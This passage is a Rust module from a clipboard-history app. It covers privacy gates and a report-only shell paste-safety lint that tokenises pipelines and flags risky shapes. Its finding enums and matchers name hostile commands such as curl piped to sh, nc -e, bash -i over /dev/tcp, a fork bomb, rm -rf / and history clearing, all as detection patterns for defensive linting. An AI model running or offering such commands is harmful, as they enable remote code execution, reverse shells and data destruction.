//! Leap-16 depth: shell-command structure parsing with a
//! paste-safety lint, link inventory with canonicalisation,
//! a tagging-rules engine with dry-run preview, log-template
//! mining with error-burst detection, embedded-payload
//! forensics (base64 / hex / data-URI blocks sniffed without
//! ever returning their decoded content), and date-mention
//! extraction with a history agenda.
//!
//! None of this duplicates earlier leaps: deep classification
//! (Leap-7) labels whole entries but never parses shell
//! grammar; paste planning (Leap-9) warns per destination but
//! does not tokenise pipelines, redirects and substitutions
//! into a scored lint; smart-paste (Leap-14) rewrites URLs in
//! place, it does not inventory, deduplicate and census every
//! link in an entry or history; collections store tags but no
//! earlier module evaluates *rules* that propose tags; no
//! module mines log templates or error bursts; the codecs
//! (Leap-6) convert what they are handed, they do not find
//! embedded encoded blocks and sniff what is inside; and
//! value conversion (Leap-9) parses one date, it does not
//! extract every date mention from prose into an agenda.
//! (Content classification, SimHash near-duplicates, tracking
//! -parameter stripping and HTML-to-Markdown were considered
//! for this leap and rejected as already covered by Leap-7,
//! Leap-8, Leap-14 and Leap-12 respectively.)
//!
//! Privacy stance, matching Leap-15: effective-sensitive
//! entries (stored flag OR re-detection from the text, see
//! [`Entry::is_sensitive`]) are excluded from every history
//! scan *before* any scanning, tokenising, decoding or
//! counting, and no report carries a withheld count, so a
//! caller cannot learn how many sensitive entries exist.
//! Per-entry entry points refuse sensitive entries. Text
//! handed in directly is refused when it looks sensitive
//! (anti-laundering), tagging-rule patterns that look
//! sensitive are refused (so rules cannot be used as a
//! presence oracle), decoded payload content is never
//! returned and a payload whose decoded form looks sensitive
//! is dropped silently, and canonicalised links have
//! credentials and sensitive query parameters stripped before
//! they can appear in any report. The shell lint reports
//! program basenames, counts and finding kinds only -- never
//! argument text, which is where pasted secrets would hide.
//! Nothing here executes, fetches or mutates anything: the
//! lint is report-only and the tagging engine is a dry run.
//!
//! Hostile-input hardening: every scan is capped, all
//! arithmetic is checked or saturating, ratios are clamped
//! to finite ranges, parsing is char-based (never byte
//! slicing at non-ASCII boundaries), glob matching is an
//! iterative bounded DP (no exponential backtracking), and
//! calendar maths validates dates (including leap years)
//! before converting.

use crate::collections::normalize_tag;
use crate::model::{looks_sensitive, Entry, EntryKind, History, Source};
use std::collections::{HashMap, HashSet};

/// Entries considered by one Leap-16 history scan. Newest
/// entries win, as stored.
pub const MAX_LEAP16_ENTRIES: usize = 5_000;
/// Bytes of one entry / text input scanned. Entries cap at
/// 256 KiB in the model; the signals here live well inside
/// this bound. Oversize direct text is refused, not cut, so
/// a caller never mistakes a partial scan for a whole one.
pub const MAX_LEAP16_SCAN_BYTES: usize = 64 * 1024;
/// Items (links, templates, payloads, mentions, assignments)
/// listed in any one report. Totals are reported separately
/// from the capped lists where the distinction matters.
pub const MAX_LEAP16_LISTED: usize = 256;
/// Shell tokens / segments retained by the shell parser.
pub const MAX_SHELL_TOKENS: usize = 512;
pub const MAX_SHELL_SEGMENTS: usize = 64;
/// Tagging rules evaluated in one preview.
pub const MAX_TAG_RULES: usize = 128;
/// Matchers / tags on one tagging rule.
pub const MAX_RULE_MATCHERS: usize = 16;
pub const MAX_RULE_TAGS: usize = 16;
/// Lines examined by one log-mining pass.
pub const MAX_LOG_LINES: usize = 8_192;
/// Decoded bytes retained while sniffing one payload.
pub const MAX_PAYLOAD_DECODED_BYTES: usize = 32 * 1024;

/// Non-sensitive entries of `history`, newest first as
/// stored, capped. The single gate every history subsystem
/// below passes through: sensitive entries are dropped here,
/// before any of their text is touched by Leap-16 code.
fn visible_entries(history: &History) -> Vec<&Entry> {
    // Bounded gate (Leap-18 pattern): examined-entry cap,
    // O(1) flag skip, oversize skip before detection, and
    // sensitivity/parse byte budgets charged before the
    // detector runs. Filtering first and capping after
    // would scan an unbounded history.
    const MAX_EXAMINED: usize = 8_192;
    const MAX_SENSITIVITY_BYTES: usize = 4 << 20;
    const MAX_PARSE_BYTES: usize = 4 << 20;
    let mut out: Vec<&Entry> = Vec::new();
    let mut sensitivity_bytes = 0usize;
    let mut parse_bytes = 0usize;
    for entry in history.entries.iter().take(MAX_EXAMINED) {
        if out.len() >= MAX_LEAP16_ENTRIES {
            break;
        }
        if entry.sensitive {
            continue;
        }
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        if sensitivity_bytes.saturating_add(entry.text.len()) > MAX_SENSITIVITY_BYTES
            || parse_bytes.saturating_add(entry.text.len()) > MAX_PARSE_BYTES
        {
            continue;
        }
        sensitivity_bytes += entry.text.len();
        if entry.is_sensitive() {
            continue;
        }
        parse_bytes += entry.text.len();
        out.push(entry);
    }
    out
}

/// Gate for text handed in directly: bounded and not
/// sensitive-looking. The refusal message is identical for
/// every sensitive shape, so it is not an oracle.
fn check_text(text: &str) -> Result<(), String> {
    if text.len() > MAX_LEAP16_SCAN_BYTES {
        return Err(format!(
            "input exceeds {MAX_LEAP16_SCAN_BYTES} byte scan cap"
        ));
    }
    if looks_sensitive(text) {
        return Err("sensitive-looking input is refused".into());
    }
    Ok(())
}

/// Gate for a single entry.
fn check_entry(entry: &Entry) -> Result<(), String> {
    if entry.sensitive {
        return Err("sensitive entries are refused".into());
    }
    if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
        return Err(format!(
            "entry exceeds {MAX_LEAP16_SCAN_BYTES} byte scan cap"
        ));
    }
    // Detector last, after the O(1) flag and length gates.
    if entry.is_sensitive() {
        return Err("sensitive entries are refused".into());
    }
    Ok(())
}

/// Clamp a ratio into `[0, 1]`, mapping non-finite to 0.
fn clamp_ratio(value: f64) -> f64 {
    if value.is_finite() {
        value.clamp(0.0, 1.0)
    } else {
        0.0
    }
}

fn ratio(part: usize, whole: usize) -> f64 {
    if whole == 0 {
        0.0
    } else {
        clamp_ratio(part as f64 / whole as f64)
    }
}

/// First `max_chars` chars of `s`, char-boundary safe.
fn truncate_chars(s: &str, max_chars: usize) -> String {
    if s.chars().count() <= max_chars {
        return s.to_string();
    }
    s.chars().take(max_chars).collect()
}

/// Lowercase with a hard cap on output size (some Unicode
/// lowercase mappings expand; the cap keeps hostile input
/// from inflating allocations).
fn lower_capped(s: &str, max_bytes: usize) -> String {
    // ASCII-only lowercasing: byte offsets in the result
    // must stay valid offsets into the original (callers
    // search this copy and slice the original). Unicode
    // lowercase can expand a character (`İ` -> 3 bytes),
    // shifting every later offset and panicking on a
    // non-char-boundary slice.
    let mut out = String::with_capacity(s.len().min(max_bytes));
    for c in s.chars() {
        let lc = c.to_ascii_lowercase();
        if out.len().saturating_add(lc.len_utf8()) > max_bytes {
            return out;
        }
        out.push(lc);
    }
    out
}

// =====================================================================
// 1. Shell-command structure parsing + paste-safety lint (report only)
// =====================================================================

/// Severity of one shell-lint finding.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum ShellSeverity {
    Low,
    Medium,
    High,
    Critical,
}

impl ShellSeverity {
    pub fn label(self) -> &'static str {
        match self {
            ShellSeverity::Low => "low",
            ShellSeverity::Medium => "medium",
            ShellSeverity::High => "high",
            ShellSeverity::Critical => "critical",
        }
    }
    fn points(self) -> u32 {
        match self {
            ShellSeverity::Low => 5,
            ShellSeverity::Medium => 20,
            ShellSeverity::High => 45,
            ShellSeverity::Critical => 80,
        }
    }
}

/// One shape the shell lint recognises. Report-only: the
/// lint never executes, rewrites or fetches anything.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ShellFindingKind {
    /// `curl ... | sh` and friends: downloaded code executed.
    PipeToShell,
    /// A downloader anywhere in the command.
    Downloader,
    /// `base64 -d | sh`, `openssl enc -d | bash`, `xxd -r | sh`.
    DecodeExec,
    /// `sudo` / `doas` / `pkexec` present.
    PrivilegeEscalation,
    /// Recursive forced removal of `/`, `~`, `*`, `.` etc.
    DestructiveRemove,
    /// `dd of=/dev/...`, `mkfs`, `shred`, `wipefs`.
    DiskOverwrite,
    /// `chmod 777` / `chmod a+rwx`.
    WorldWritableChmod,
    /// The classic `:(){ :|:& };:` shape.
    ForkBomb,
    /// `nc -e`, `bash -i` with `/dev/tcp`, `socat ... exec`.
    ReverseShell,
    /// A listening socket (`nc -l`, `socat ... listen`).
    NetworkListener,
    /// `eval`, `sh -c "$(...)"`, `source <(curl ...)`.
    DynamicEval,
    /// `history -c`, `unset HISTFILE`, `HISTSIZE=0`.
    HistoryTamper,
    /// `curl -k` / `--insecure`, `wget --no-check-certificate`.
    InsecureDownload,
    /// Output redirected onto a device or system path.
    RedirectToSystemPath,
    /// Command substitution `$(...)` or backticks present.
    CommandSubstitution,
    /// Several commands chained with `;`, `&&` or `||`.
    ChainedCommands,
    /// A background job (`&`) present.
    BackgroundJob,
    /// `rm` with recursive+force flags (non-root target).
    RecursiveForceRemove,
    /// Package installed from a URL / globally.
    RemotePackageInstall,
    /// Firewall rules flushed (`iptables -F`, `nft flush`).
    FirewallFlush,
    /// Power/service state change (`shutdown`, `reboot`,
    /// `systemctl stop ...`).
    PowerState,
    /// Mass/forced process kill (`killall -9`, `pkill -9`).
    ProcessKill,
    /// System path tampering (recursive chown of `/` or
    /// `/etc`, moving files over system paths, truncating
    /// system logs).
    SystemPathTamper,
    /// History-rewriting git (`push --force`, `reset
    /// --hard`, `clean -fdx`).
    ForcePush,
    /// Privileged container / host-root mount.
    ContainerEscape,
    /// Infrastructure destruction (`kubectl delete`,
    /// `terraform destroy`, recursive cloud delete).
    InfraDestroy,
}

impl ShellFindingKind {
    pub fn label(self) -> &'static str {
        match self {
            ShellFindingKind::PipeToShell => "pipe-to-shell",
            ShellFindingKind::Downloader => "downloader",
            ShellFindingKind::DecodeExec => "decode-and-execute",
            ShellFindingKind::PrivilegeEscalation => "privilege-escalation",
            ShellFindingKind::DestructiveRemove => "destructive-remove",
            ShellFindingKind::DiskOverwrite => "disk-overwrite",
            ShellFindingKind::WorldWritableChmod => "world-writable-chmod",
            ShellFindingKind::ForkBomb => "fork-bomb",
            ShellFindingKind::ReverseShell => "reverse-shell",
            ShellFindingKind::NetworkListener => "network-listener",
            ShellFindingKind::DynamicEval => "dynamic-eval",
            ShellFindingKind::HistoryTamper => "history-tamper",
            ShellFindingKind::InsecureDownload => "insecure-download",
            ShellFindingKind::RedirectToSystemPath => "redirect-to-system-path",
            ShellFindingKind::CommandSubstitution => "command-substitution",
            ShellFindingKind::ChainedCommands => "chained-commands",
            ShellFindingKind::BackgroundJob => "background-job",
            ShellFindingKind::RecursiveForceRemove => "recursive-force-remove",
            ShellFindingKind::RemotePackageInstall => "remote-package-install",
            ShellFindingKind::FirewallFlush => "firewall-flush",
            ShellFindingKind::PowerState => "power-state",
            ShellFindingKind::ProcessKill => "process-kill",
            ShellFindingKind::SystemPathTamper => "system-path-tamper",
            ShellFindingKind::ForcePush => "force-push",
            ShellFindingKind::ContainerEscape => "container-escape",
            ShellFindingKind::InfraDestroy => "infra-destroy",
        }
    }
    fn detail(self) -> &'static str {
        match self {
            ShellFindingKind::PipeToShell => {
                "downloaded or piped content is executed by a shell/interpreter"
            }
            ShellFindingKind::Downloader => "command downloads from the network",
            ShellFindingKind::DecodeExec => "decoded content is executed",
            ShellFindingKind::PrivilegeEscalation => "command runs with elevated privileges",
            ShellFindingKind::DestructiveRemove => {
                "recursive forced removal aimed at a root/home/wildcard target"
            }
            ShellFindingKind::DiskOverwrite => "command writes raw data to a disk/device",
            ShellFindingKind::WorldWritableChmod => "permissions made world-writable",
            ShellFindingKind::ForkBomb => "self-replicating function definition",
            ShellFindingKind::ReverseShell => "interactive shell wired to a network socket",
            ShellFindingKind::NetworkListener => "command opens a listening socket",
            ShellFindingKind::DynamicEval => "dynamically constructed code is evaluated",
            ShellFindingKind::HistoryTamper => "shell history is cleared or disabled",
            ShellFindingKind::InsecureDownload => "TLS certificate verification disabled",
            ShellFindingKind::RedirectToSystemPath => {
                "output redirected onto a device or system path"
            }
            ShellFindingKind::CommandSubstitution => "command substitution present",
            ShellFindingKind::ChainedCommands => "multiple commands chained together",
            ShellFindingKind::BackgroundJob => "command backgrounded",
            ShellFindingKind::RecursiveForceRemove => "recursive forced removal",
            ShellFindingKind::RemotePackageInstall => "package installed from a remote source",
            ShellFindingKind::FirewallFlush => "firewall rules are flushed",
            ShellFindingKind::PowerState => "machine or service power state is changed",
            ShellFindingKind::ProcessKill => "processes are force-killed en masse",
            ShellFindingKind::SystemPathTamper => "system paths are overwritten, moved or re-owned",
            ShellFindingKind::ForcePush => "git history or working tree is force-rewritten",
            ShellFindingKind::ContainerEscape => {
                "container runs privileged or mounts the host root"
            }
            ShellFindingKind::InfraDestroy => "infrastructure resources are destroyed",
        }
    }
}

/// Overall paste verdict for a shell snippet.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ShellVerdict {
    /// Nothing recognised; still only a heuristic.
    NoFindings,
    Caution,
    Dangerous,
    /// Do not paste this into a terminal.
    Block,
}

impl ShellVerdict {
    pub fn label(self) -> &'static str {
        match self {
            ShellVerdict::NoFindings => "no-findings",
            ShellVerdict::Caution => "caution",
            ShellVerdict::Dangerous => "dangerous",
            ShellVerdict::Block => "block",
        }
    }
}

/// One pipeline segment: program basename and shape counts.
/// Argument *text* is deliberately not retained.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ShellSegment {
    /// Basename of the program word (`curl`, `rm`, ...), or
    /// empty for a segment with only assignments/redirects.
    pub program: String,
    pub arg_count: usize,
    pub env_assignments: usize,
    pub redirects: usize,
    /// Pipeline this segment belongs to (0-based); segments
    /// in one pipeline are joined by `|`.
    pub pipeline: usize,
    /// True when the segment was reached through `sudo` etc.
    pub elevated: bool,
}

/// One lint finding. `segment` indexes
/// [`ShellLintReport::segments`] when applicable.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ShellFinding {
    pub kind: ShellFindingKind,
    pub severity: ShellSeverity,
    pub segment: Option<usize>,
    pub detail: &'static str,
}

/// Result of linting one shell snippet.
#[derive(Clone, Debug, PartialEq)]
pub struct ShellLintReport {
    pub segments: Vec<ShellSegment>,
    pub findings: Vec<ShellFinding>,
    /// 0..=100, saturating sum of finding points, capped.
    pub risk_score: u32,
    pub verdict: ShellVerdict,
    pub pipelines: usize,
    pub substitutions: usize,
    pub quoted_args: usize,
    pub total_redirects: usize,
    /// True when token/segment caps cut the parse short.
    pub truncated: bool,
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum ShellToken {
    Word(String),
    Pipe,
    AndIf,
    OrIf,
    Semi,
    Background,
    Redirect(String),
}

struct ShellParse {
    tokens: Vec<ShellToken>,
    substitutions: usize,
    quoted_args: usize,
    truncated: bool,
}

/// Tokenise a shell snippet: quotes, escapes, comments,
/// operators, redirects, command substitution counting.
/// Bounded and panic-free on any input, including
/// unterminated quotes (the rest is taken literally).
#[allow(unused_assignments)] // final macro flush
fn tokenise_shell(text: &str) -> ShellParse {
    let chars: Vec<char> = text.chars().take(MAX_LEAP16_SCAN_BYTES).collect();
    let mut tokens: Vec<ShellToken> = Vec::new();
    let mut substitutions = 0usize;
    let mut quoted_args = 0usize;
    let mut truncated = false;
    let mut i = 0usize;
    let mut word = String::new();
    let mut word_started = false;
    let mut word_quoted = false;

    macro_rules! flush_word {
        () => {
            if word_started {
                if word_quoted {
                    quoted_args = quoted_args.saturating_add(1);
                }
                if tokens.len() >= MAX_SHELL_TOKENS {
                    truncated = true;
                } else {
                    tokens.push(ShellToken::Word(std::mem::take(&mut word)));
                }
                word.clear();
                word_started = false;
                word_quoted = false;
            }
        };
    }
    macro_rules! push_token {
        ($t:expr) => {
            flush_word!();
            if tokens.len() >= MAX_SHELL_TOKENS {
                truncated = true;
            } else {
                tokens.push($t);
            }
        };
    }

    while i < chars.len() {
        let c = chars[i];
        match c {
            '\\' => {
                word_started = true;
                if i + 1 < chars.len() {
                    // Escaped newline is a line continuation.
                    if chars[i + 1] != '\n' {
                        word.push(chars[i + 1]);
                    }
                    i += 2;
                } else {
                    i += 1;
                }
            }
            '\'' => {
                word_started = true;
                word_quoted = true;
                i += 1;
                while i < chars.len() && chars[i] != '\'' {
                    word.push(chars[i]);
                    i += 1;
                }
                i = i.saturating_add(1).min(chars.len());
            }
            '"' => {
                word_started = true;
                word_quoted = true;
                i += 1;
                while i < chars.len() && chars[i] != '"' {
                    if chars[i] == '\\' && i + 1 < chars.len() {
                        word.push(chars[i + 1]);
                        i += 2;
                    } else if chars[i] == '$' && i + 1 < chars.len() && chars[i + 1] == '(' {
                        substitutions = substitutions.saturating_add(1);
                        word.push_str("$(");
                        i += 2;
                    } else if chars[i] == '`' {
                        substitutions = substitutions.saturating_add(1);
                        word.push('`');
                        i += 1;
                    } else {
                        word.push(chars[i]);
                        i += 1;
                    }
                }
                i = i.saturating_add(1).min(chars.len());
            }
            '`' => {
                word_started = true;
                substitutions = substitutions.saturating_add(1);
                word.push('`');
                i += 1;
                while i < chars.len() && chars[i] != '`' {
                    word.push(chars[i]);
                    i += 1;
                }
                if i < chars.len() {
                    word.push('`');
                    i += 1;
                }
            }
            '$' if i + 1 < chars.len() && chars[i + 1] == '(' => {
                word_started = true;
                substitutions = substitutions.saturating_add(1);
                // Consume to the matching close paren (bounded
                // depth), keeping the inner text inside the
                // word so `$(curl ...)` stays recognisable.
                let mut depth = 0usize;
                while i < chars.len() {
                    let ch = chars[i];
                    word.push(ch);
                    if ch == '(' {
                        depth = depth.saturating_add(1);
                    } else if ch == ')' {
                        depth = depth.saturating_sub(1);
                        i += 1;
                        if depth == 0 {
                            break;
                        }
                        continue;
                    }
                    i += 1;
                }
            }
            '#' if !word_started => {
                // Comment to end of line.
                while i < chars.len() && chars[i] != '\n' {
                    i += 1;
                }
            }
            '|' => {
                if i + 1 < chars.len() && chars[i + 1] == '|' {
                    push_token!(ShellToken::OrIf);
                    i += 2;
                } else {
                    push_token!(ShellToken::Pipe);
                    i += 1;
                }
            }
            '&' => {
                if i + 1 < chars.len() && chars[i + 1] == '&' {
                    push_token!(ShellToken::AndIf);
                    i += 2;
                } else if i + 1 < chars.len() && chars[i + 1] == '>' {
                    // &>file redirect.
                    flush_word!();
                    i += 2;
                    let (target, next) = read_redirect_target(&chars, i);
                    i = next;
                    if tokens.len() < MAX_SHELL_TOKENS {
                        tokens.push(ShellToken::Redirect(target));
                    } else {
                        truncated = true;
                    }
                } else {
                    push_token!(ShellToken::Background);
                    i += 1;
                }
            }
            ';' | '\n' => {
                push_token!(ShellToken::Semi);
                i += 1;
            }
            '>' | '<' => {
                // A bare fd number directly before >/< (2>)
                // belongs to the redirect, not a word.
                if word_started && !word.is_empty() && word.chars().all(|d| d.is_ascii_digit()) {
                    word.clear();
                    word_started = false;
                    word_quoted = false;
                } else {
                    flush_word!();
                }
                let mut j = i + 1;
                if j < chars.len() && (chars[j] == '>' || chars[j] == '&' || chars[j] == '|') {
                    j += 1;
                }
                // Process substitution <(...) / >(...).
                if j < chars.len() && chars[j] == '(' {
                    substitutions = substitutions.saturating_add(1);
                    let mut depth = 0usize;
                    let mut inner = String::new();
                    while j < chars.len() {
                        let ch = chars[j];
                        inner.push(ch);
                        if ch == '(' {
                            depth = depth.saturating_add(1);
                        } else if ch == ')' {
                            depth = depth.saturating_sub(1);
                            j += 1;
                            if depth == 0 {
                                break;
                            }
                            continue;
                        }
                        j += 1;
                    }
                    if tokens.len() < MAX_SHELL_TOKENS {
                        tokens.push(ShellToken::Word(inner));
                    } else {
                        truncated = true;
                    }
                    i = j;
                } else {
                    let (target, next) = read_redirect_target(&chars, j);
                    i = next;
                    if tokens.len() < MAX_SHELL_TOKENS {
                        tokens.push(ShellToken::Redirect(target));
                    } else {
                        truncated = true;
                    }
                }
            }
            c if c.is_whitespace() => {
                flush_word!();
                i += 1;
            }
            _ => {
                word_started = true;
                if word.len() < 4096 {
                    word.push(c);
                }
                i += 1;
            }
        }
        if tokens.len() >= MAX_SHELL_TOKENS && i < chars.len() {
            truncated = true;
            // Keep scanning cheaply is pointless; stop.
            break;
        }
    }
    flush_word!();
    ShellParse {
        tokens,
        substitutions,
        quoted_args,
        truncated,
    }
}

/// Read a redirect target word starting at `start` (skipping
/// blanks). Returns the target and the next index.
fn read_redirect_target(chars: &[char], start: usize) -> (String, usize) {
    let mut i = start;
    while i < chars.len() && (chars[i] == ' ' || chars[i] == '\t') {
        i += 1;
    }
    let mut out = String::new();
    while i < chars.len() {
        let c = chars[i];
        if c.is_whitespace() || matches!(c, '|' | '&' | ';' | '>' | '<') {
            break;
        }
        if out.len() < 1024 {
            out.push(c);
        }
        i += 1;
    }
    (out, i)
}

/// Basename of a program word, lowercased, capped.
fn program_basename(word: &str) -> String {
    let base = word.rsplit('/').next().unwrap_or(word);
    truncate_chars(&lower_capped(base, 128), 64)
}

fn is_env_assignment(word: &str) -> bool {
    let mut chars = word.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    for c in chars {
        if c == '=' {
            return true;
        }
        if !(c.is_ascii_alphanumeric() || c == '_') {
            return false;
        }
    }
    false
}

const SHELLS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "fish", "ash", "csh", "tcsh",
];
const INTERPRETERS: &[&str] = &[
    "python", "python3", "perl", "ruby", "node", "php", "lua", "tclsh",
];
const DOWNLOADERS: &[&str] = &["curl", "wget", "aria2c", "axel", "fetch"];
const ELEVATORS: &[&str] = &["sudo", "doas", "pkexec", "run0"];

/// Internal per-segment working form (args retained only
/// for the duration of the lint, never reported).
struct RawSegment {
    program: String,
    args: Vec<String>,
    env_assignments: usize,
    redirects: Vec<String>,
    pipeline: usize,
    elevated: bool,
    program_found: bool,
    /// Program word as written (for `$(curl` detection).
    raw_words: Vec<String>,
}

#[allow(unused_assignments)] // final macro finish
fn build_segments(tokens: &[ShellToken]) -> (Vec<RawSegment>, usize, bool, bool, bool) {
    let mut segments: Vec<RawSegment> = Vec::new();
    let mut pipeline = 0usize;
    let mut chained = false;
    let mut background = false;
    let mut cur = RawSegment {
        program: String::new(),
        args: Vec::new(),
        env_assignments: 0,
        redirects: Vec::new(),
        pipeline,
        elevated: false,
        program_found: false,
        raw_words: Vec::new(),
    };
    let mut cur_has_content = false;
    let mut truncated = false;

    macro_rules! finish {
        () => {
            if cur_has_content {
                if segments.len() >= MAX_SHELL_SEGMENTS {
                    truncated = true;
                } else {
                    segments.push(std::mem::replace(
                        &mut cur,
                        RawSegment {
                            program: String::new(),
                            args: Vec::new(),
                            env_assignments: 0,
                            redirects: Vec::new(),
                            pipeline,
                            elevated: false,
                            program_found: false,
                            raw_words: Vec::new(),
                        },
                    ));
                }
            } else {
                cur = RawSegment {
                    program: String::new(),
                    args: Vec::new(),
                    env_assignments: 0,
                    redirects: Vec::new(),
                    pipeline,
                    elevated: false,
                    program_found: false,
                    raw_words: Vec::new(),
                };
            }
            cur_has_content = false;
        };
    }

    for token in tokens {
        match token {
            ShellToken::Word(w) => {
                cur_has_content = true;
                if cur.raw_words.len() < 128 {
                    cur.raw_words.push(lower_capped(w, 1024));
                } else {
                    truncated = true;
                }
                if !cur.program_found {
                    if is_env_assignment(w) {
                        cur.env_assignments = cur.env_assignments.saturating_add(1);
                        continue;
                    }
                    let base = program_basename(w);
                    if ELEVATORS.contains(&base.as_str()) {
                        cur.elevated = true;
                        // Keep looking for the real program;
                        // remember the elevator as program if
                        // nothing follows.
                        if cur.program.is_empty() {
                            cur.program = base;
                        }
                        continue;
                    }
                    cur.program = base;
                    cur.program_found = true;
                } else if cur.args.len() < 128 {
                    cur.args.push(lower_capped(w, 1024));
                } else {
                    truncated = true;
                }
            }
            ShellToken::Redirect(target) => {
                cur_has_content = true;
                if cur.redirects.len() < 32 {
                    cur.redirects.push(lower_capped(target, 512));
                } else {
                    truncated = true;
                }
            }
            ShellToken::Pipe => {
                finish!();
                cur.pipeline = pipeline;
            }
            ShellToken::AndIf | ShellToken::OrIf | ShellToken::Semi => {
                finish!();
                pipeline = pipeline.saturating_add(1);
                cur.pipeline = pipeline;
                chained = true;
            }
            ShellToken::Background => {
                finish!();
                pipeline = pipeline.saturating_add(1);
                cur.pipeline = pipeline;
                background = true;
            }
        }
    }
    finish!();
    // A lone trailing separator does not make a chain.
    let chained = chained && segments.len() > 1;
    // Segment/arg/redirect truncation is reported, never
    // silently dropped: a dangerous tail past the caps
    // must not read as a clean lint.
    (
        segments,
        pipeline.saturating_add(1),
        chained,
        background,
        truncated,
    )
}

fn has_flag(args: &[String], short: char, long: &str) -> bool {
    args.iter().any(|a| {
        a == long
            || (a.starts_with('-') && !a.starts_with("--") && a.chars().skip(1).any(|c| c == short))
    })
}

fn any_arg_contains(args: &[String], needle: &str) -> bool {
    args.iter().any(|a| a.contains(needle))
}

/// Lint one shell snippet. Sensitive-looking input is
/// refused; nothing is executed and no argument text is
/// reported.
pub fn shell_lint_text(text: &str) -> Result<ShellLintReport, String> {
    check_text(text)?;
    let parse = tokenise_shell(text);
    let (raw, pipelines, chained, background, segment_truncated) = build_segments(&parse.tokens);
    let mut findings: Vec<ShellFinding> = Vec::new();
    let mut add = |kind: ShellFindingKind, severity: ShellSeverity, segment: Option<usize>| {
        if findings.len() < MAX_LEAP16_LISTED
            && !findings
                .iter()
                .any(|f| f.kind == kind && f.segment == segment)
        {
            findings.push(ShellFinding {
                kind,
                severity,
                segment,
                detail: kind.detail(),
            });
        }
    };

    let lower_all = lower_capped(text, MAX_LEAP16_SCAN_BYTES);
    if lower_all.contains(":(){") || lower_all.contains(":() {") {
        add(ShellFindingKind::ForkBomb, ShellSeverity::Critical, None);
    }
    if parse.substitutions > 0 {
        add(
            ShellFindingKind::CommandSubstitution,
            ShellSeverity::Low,
            None,
        );
    }
    if chained {
        add(ShellFindingKind::ChainedCommands, ShellSeverity::Low, None);
    }
    if background {
        add(ShellFindingKind::BackgroundJob, ShellSeverity::Low, None);
    }

    for (idx, seg) in raw.iter().enumerate() {
        let prog = seg.program.as_str();
        let args = &seg.args;
        if seg.elevated {
            add(
                ShellFindingKind::PrivilegeEscalation,
                ShellSeverity::Medium,
                Some(idx),
            );
        }
        if DOWNLOADERS.contains(&prog) {
            add(ShellFindingKind::Downloader, ShellSeverity::Low, Some(idx));
            if has_flag(args, 'k', "--insecure") || any_arg_contains(args, "--no-check-certificate")
            {
                add(
                    ShellFindingKind::InsecureDownload,
                    ShellSeverity::High,
                    Some(idx),
                );
            }
        }
        // Pipe-to-shell / decode-exec: this segment is a
        // shell/interpreter and an earlier segment in the
        // same pipeline downloads or decodes.
        if SHELLS.contains(&prog) || INTERPRETERS.contains(&prog) {
            for prev in raw.iter().take(idx) {
                if prev.pipeline != seg.pipeline {
                    continue;
                }
                if DOWNLOADERS.contains(&prev.program.as_str()) {
                    add(
                        ShellFindingKind::PipeToShell,
                        ShellSeverity::Critical,
                        Some(idx),
                    );
                }
                let decodes = (prev.program == "base64"
                    && (has_flag(&prev.args, 'd', "--decode")
                        || has_flag(&prev.args, 'D', "--decode")))
                    || (prev.program == "openssl" && any_arg_contains(&prev.args, "-d"))
                    || (prev.program == "xxd" && has_flag(&prev.args, 'r', "-r"))
                    || prev.program == "uudecode";
                if decodes {
                    add(
                        ShellFindingKind::DecodeExec,
                        ShellSeverity::Critical,
                        Some(idx),
                    );
                }
            }
            // `sh -c "$(curl ...)"`, `bash <(curl ...)`.
            let joined = seg.raw_words.join(" ");
            if joined.contains("$(curl")
                || joined.contains("$(wget")
                || joined.contains("<(curl")
                || joined.contains("<(wget")
                || joined.contains("`curl")
                || joined.contains("`wget")
            {
                add(
                    ShellFindingKind::PipeToShell,
                    ShellSeverity::Critical,
                    Some(idx),
                );
                add(
                    ShellFindingKind::DynamicEval,
                    ShellSeverity::High,
                    Some(idx),
                );
            }
            if any_arg_contains(args, "/dev/tcp/") || any_arg_contains(args, "/dev/udp/") {
                add(
                    ShellFindingKind::ReverseShell,
                    ShellSeverity::Critical,
                    Some(idx),
                );
            }
        }
        if prog == "eval" || prog == "source" || prog == "." {
            let joined = seg.raw_words.join(" ");
            if joined.contains("$(") || joined.contains("curl") || joined.contains("wget") {
                add(
                    ShellFindingKind::DynamicEval,
                    ShellSeverity::High,
                    Some(idx),
                );
            } else {
                add(
                    ShellFindingKind::DynamicEval,
                    ShellSeverity::Medium,
                    Some(idx),
                );
            }
        }
        if prog == "rm" {
            let recursive =
                has_flag(args, 'r', "--recursive") || has_flag(args, 'R', "--recursive");
            let force = has_flag(args, 'f', "--force");
            let catastrophic = args.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "/" | "/*"
                        | "~"
                        | "~/"
                        | "$home"
                        | "*"
                        | "."
                        | ".."
                        | "./*"
                        | "--no-preserve-root"
                ) || a.starts_with("/etc")
                    || a.starts_with("/usr")
                    || a.starts_with("/var")
                    || a.starts_with("/boot")
            });
            if recursive && catastrophic {
                add(
                    ShellFindingKind::DestructiveRemove,
                    if seg.elevated {
                        ShellSeverity::Critical
                    } else {
                        ShellSeverity::High
                    },
                    Some(idx),
                );
            } else if recursive && force {
                add(
                    ShellFindingKind::RecursiveForceRemove,
                    ShellSeverity::Medium,
                    Some(idx),
                );
            }
        }
        if prog == "dd" && args.iter().any(|a| a.starts_with("of=/dev/")) {
            add(
                ShellFindingKind::DiskOverwrite,
                ShellSeverity::Critical,
                Some(idx),
            );
        }
        if prog.starts_with("mkfs") || matches!(prog, "shred" | "wipefs" | "blkdiscard") {
            add(
                ShellFindingKind::DiskOverwrite,
                ShellSeverity::High,
                Some(idx),
            );
        }
        if prog == "chmod"
            && args
                .iter()
                .any(|a| a == "777" || a == "0777" || a.contains("a+rwx") || a.contains("o+w"))
        {
            add(
                ShellFindingKind::WorldWritableChmod,
                ShellSeverity::High,
                Some(idx),
            );
        }
        if prog == "nc" || prog == "ncat" || prog == "netcat" {
